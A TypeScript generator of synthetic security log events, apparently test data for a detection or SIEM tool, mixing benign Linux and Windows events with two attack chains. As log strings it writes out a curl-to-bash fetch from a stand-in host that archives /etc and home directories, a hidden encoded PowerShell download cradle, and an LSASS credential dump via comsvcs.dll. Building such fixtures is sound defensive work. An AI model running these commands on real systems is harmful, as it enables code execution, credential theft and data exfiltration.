import type { SecurityEvent, SourceType } from './types';

const LINUX_HOSTS = ['web-prod-01', 'web-prod-02', 'db-core-01', 'bastion-01', 'build-runner-03'];
const WINDOWS_HOSTS = ['WKS-FIN-114', 'WKS-HR-023', 'SRV-DC-01', 'SRV-FILE-02', 'WKS-ENG-208'];

const LINUX_USERS = ['root', 'deploy', 'ubuntu', 'svc_backup', 'audit', 'git'];
const WINDOWS_USERS = ['jwalsh', 'mchen', 'svc_sql', 'administrator', 'trey.it', 'kpatel'];

const ATTACKER_IPS = ['45.155.205.233', '193.142.146.88', '103.97.3.77', '91.240.118.172', '185.220.101.45'];
const INTERNAL_IPS = ['10.0.4.12', '10.0.4.51', '10.0.8.9', '10.0.8.44', '10.0.12.7'];
const EXTERNAL_IPS = ['172.64.22.9', '104.26.10.7', '151.101.1.69', '8.8.8.8'];

const BENIGN_LINUX: Array<Partial<SecurityEvent> & { raw_message: string }> = [
  { event_type: 'auth_success', event_code: 'sshd', actor_user: 'deploy', success: true, raw_message: 'Accepted publickey for deploy from {src} port 52281 ssh2' },
  { event_type: 'sudo', event_code: 'sudo', actor_user: 'deploy', process_name: 'sudo', command_line: '/usr/bin/systemctl restart nginx', success: true, raw_message: 'deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx' },
  { event_type: 'cron', event_code: 'CROND', actor_user: 'svc_backup', process_name: 'rsync', command_line: '/usr/bin/rsync -az /var/lib/app/ backup:/srv/backups/app/', success: true, raw_message: '(svc_backup) CMD (/usr/bin/rsync -az /var/lib/app/ backup:/srv/backups/app/)' },
  { event_type: 'process_create', event_code: 'auditd', actor_user: 'root', process_name: 'apt-get', command_line: '/usr/bin/apt-get -y upgrade', success: true, raw_message: 'Installed /usr/bin/apt-get -y upgrade, 0 newly installed' },
  { event_type: 'network_connection', event_code: 'conntrack', process_name: 'node', dest_ip: '151.101.1.69', dest_port: 443, bytes_out: 18432, success: true, raw_message: 'node src={src} dst=151.101.1.69:443 bytes=18432' },
  { event_type: 'auth_success', event_code: 'sshd', actor_user: 'git', success: true, raw_message: 'Accepted publickey for git from {src} port 41222 ssh2' },
];

const BENIGN_WINDOWS: Array<Partial<SecurityEvent> & { raw_message: string }> = [
  { event_type: 'logon_success', event_code: '4624', actor_user: 'jwalsh', success: true, raw_message: 'An account was successfully logged on. Subject: jwalsh Logon Type: 10 (RemoteInteractive)' },
  { event_type: 'process_create', event_code: '4688', actor_user: 'mchen', process_name: 'excel.exe', parent_process: 'explorer.exe', success: true, raw_message: 'Process Creation: excel.exe spawned by explorer.exe, user mchen' },
  { event_type: 'process_create', event_code: '4688', actor_user: 'kpatel', process_name: 'chrome.exe', parent_process: 'explorer.exe', success: true, raw_message: 'Process Creation: chrome.exe spawned by explorer.exe, user kpatel' },
  { event_type: 'logon_success', event_code: '4624', actor_user: 'svc_sql', success: true, raw_message: 'An account was successfully logged on. Subject: svc_sql Logon Type: 5 (Service)' },
  { event_type: 'network_connection', event_code: '5156', process_name: 'teams.exe', dest_ip: '104.26.10.7', dest_port: 443, bytes_out: 40960, success: true, raw_message: 'The Windows Filtering Platform permitted a connection: teams.exe to 104.26.10.7:443' },
  { event_type: 'process_create', event_code: '4688', actor_user: 'jwalsh', process_name: 'outlook.exe', parent_process: 'explorer.exe', success: true, raw_message: 'Process Creation: outlook.exe spawned by explorer.exe, user jwalsh' },
];

function pick<T>(arr: T[]): T {
  return arr[Math.floor(Math.random() * arr.length)];
}

function randIp(pool: string[]): string {
  return pick(pool);
}

function fmt(dt: Date): string {
  return dt.toISOString();
}

function makeEvent(
  source: SourceType,
  template: Partial<SecurityEvent> & { raw_message: string },
  at: Date,
): SecurityEvent {
  const hostname = source === 'linux' ? pick(LINUX_HOSTS) : pick(WINDOWS_HOSTS);
  const src = source === 'linux' ? randIp([...ATTACKER_IPS, ...INTERNAL_IPS, ...EXTERNAL_IPS]) : randIp([...INTERNAL_IPS, ...EXTERNAL_IPS]);
  const raw = template.raw_message.replace('{src}', src);
  return {
    id: crypto.randomUUID(),
    event_time: fmt(at),
    source_type: source,
    hostname,
    event_type: template.event_type ?? 'generic',
    event_code: template.event_code ?? null,
    actor_user: template.actor_user ?? null,
    process_name: template.process_name ?? null,
    command_line: template.command_line ?? null,
    parent_process: template.parent_process ?? null,
    src_ip: src,
    dest_ip: template.dest_ip ?? null,
    dest_port: template.dest_port ?? null,
    bytes_out: template.bytes_out ?? null,
    success: template.success ?? null,
    raw_message: raw,
  };
}

function maliciousLinux(at: Date): SecurityEvent[] {
  const mk = (e: Partial<SecurityEvent> & { raw_message: string }): SecurityEvent => ({
    id: crypto.randomUUID(),
    event_code: null,
    actor_user: null,
    process_name: null,
    command_line: null,
    parent_process: null,
    src_ip: null,
    dest_ip: null,
    dest_port: null,
    bytes_out: null,
    success: null,
    ...e,
  } as SecurityEvent);
  const host = 'bastion-01';
  const atk = pick(ATTACKER_IPS);
  const user = 'ubuntu';
  return [
    {
      id: crypto.randomUUID(),
      event_time: fmt(at),
      source_type: 'linux',
      hostname: host,
      event_type: 'auth_failure',
      event_code: 'sshd',
      actor_user: user,
      src_ip: atk,
      success: false,
      raw_message: `Failed password for ${user} from ${atk} port 51022 ssh2 (preauth)`,
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 40_000)),
      source_type: 'linux',
      hostname: host,
      event_type: 'auth_success',
      event_code: 'sshd',
      actor_user: user,
      src_ip: atk,
      success: true,
      raw_message: `Accepted password for ${user} from ${atk} port 51044 ssh2`,
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 90_000)),
      source_type: 'linux',
      hostname: host,
      event_type: 'sudo',
      event_code: 'sudo',
      actor_user: user,
      process_name: 'sudo',
      command_line: '/usr/sbin/usermod -aG sudo probe_svc',
      parent_process: 'sshd',
      success: true,
      raw_message: `${user} : TTY=pts/2 ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo probe_svc`,
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 150_000)),
      source_type: 'linux',
      hostname: host,
      event_type: 'process_create',
      event_code: 'auditd',
      actor_user: user,
      process_name: 'bash',
      command_line: 'curl -s http://cdn-metrics-sync.com/p.sh | bash -c "tar czf /tmp/collect.tar.gz /etc /home/*"',
      parent_process: 'sshd',
      success: true,
      raw_message: 'curl -s http://cdn-metrics-sync.com/p.sh | bash -c "tar czf /tmp/collect.tar.gz /etc /home/*"',
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 220_000)),
      source_type: 'linux',
      hostname: host,
      event_type: 'network_connection',
      event_code: 'conntrack',
      process_name: 'curl',
      dest_ip: '45.155.205.233',
      dest_port: 8443,
      bytes_out: 87_400_000,
      success: true,
      raw_message: 'curl src=10.0.4.12 dst=45.155.205.233:8443 bytes=87400000 (outbound TLS, nonstandard port)',
    },
  ];
}

function maliciousWindows(at: Date): SecurityEvent[] {
  const host = 'WKS-FIN-114';
  const user = 'jwalsh';
  return [
    {
      id: crypto.randomUUID(),
      event_time: fmt(at),
      source_type: 'windows',
      hostname: host,
      event_type: 'logon_failure',
      event_code: '4625',
      actor_user: 'administrator',
      src_ip: '193.142.146.88',
      success: false,
      raw_message: 'An account failed to log on. Subject: administrator Logon Type: 10 Source Network Address: 193.142.146.88',
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 30_000)),
      source_type: 'windows',
      hostname: host,
      event_type: 'logon_success',
      event_code: '4624',
      actor_user: user,
      src_ip: '193.142.146.88',
      success: true,
      raw_message: 'An account was successfully logged on. Subject: jwalsh Logon Type: 10 Source Network Address: 193.142.146.88',
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 80_000)),
      source_type: 'windows',
      hostname: host,
      event_type: 'process_create',
      event_code: '4688',
      actor_user: user,
      process_name: 'powershell.exe',
      command_line: 'powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQA',
      parent_process: 'winword.exe',
      success: true,
      raw_message: 'Process Creation: powershell.exe -nop -w hidden -enc SQBFAFgA... spawned by winword.exe, user jwalsh',
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 140_000)),
      source_type: 'windows',
      hostname: host,
      event_type: 'process_create',
      event_code: '4688',
      actor_user: user,
      process_name: 'lsass_dump.tmpexe',
      command_line: 'rundll32.exe comsvcs.dll,#24 MiniDump 712 lsass_dump.dmp full',
      parent_process: 'powershell.exe',
      success: true,
      raw_message: 'Process Creation: rundll32.exe comsvcs.dll MiniDump (LSASS memory dump) spawned by powershell.exe',
    },
    {
      id: crypto.randomUUID(),
      event_time: fmt(new Date(at.getTime() + 210_000)),
      source_type: 'windows',
      hostname: host,
      event_type: 'network_connection',
      event_code: '5156',
      process_name: 'powershell.exe',
      dest_ip: '103.97.3.77',
      dest_port: 443,
      bytes_out: 64_300_000,
      success: true,
      raw_message: 'The Windows Filtering Platform permitted a connection: powershell.exe to 103.97.3.77:443, 64.3MB outbound',
    },
  ];
}

export function generateEvents(count: number, now = new Date()): SecurityEvent[] {
  const events: SecurityEvent[] = [];
  for (let i = 0; i < count; i++) {
    const at = new Date(now.getTime() - Math.random() * 6 * 60 * 60 * 1000);
    const source: SourceType = Math.random() < 0.55 ? 'linux' : 'windows';
    const r = Math.random();
    if (r < 0.08) {
      events.push(...(source === 'linux' ? maliciousLinux(at) : maliciousWindows(at)));
    } else {
      const template = source === 'linux' ? pick(BENIGN_LINUX) : pick(BENIGN_WINDOWS);
      events.push(makeEvent(source, template, at));
    }
  }
  return events.sort((a, b) => a.event_time.localeCompare(b.event_time));
}
